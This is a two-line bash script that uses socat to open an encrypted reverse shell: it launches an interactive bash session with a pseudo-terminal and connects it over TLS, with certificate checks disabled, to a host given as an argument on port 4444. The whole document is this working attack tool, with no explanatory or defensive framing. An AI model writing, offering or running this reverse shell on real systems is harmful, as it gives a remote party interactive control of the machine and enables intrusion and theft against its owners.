#!/bin/bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane openssl-connect:$1:4444,verify=0
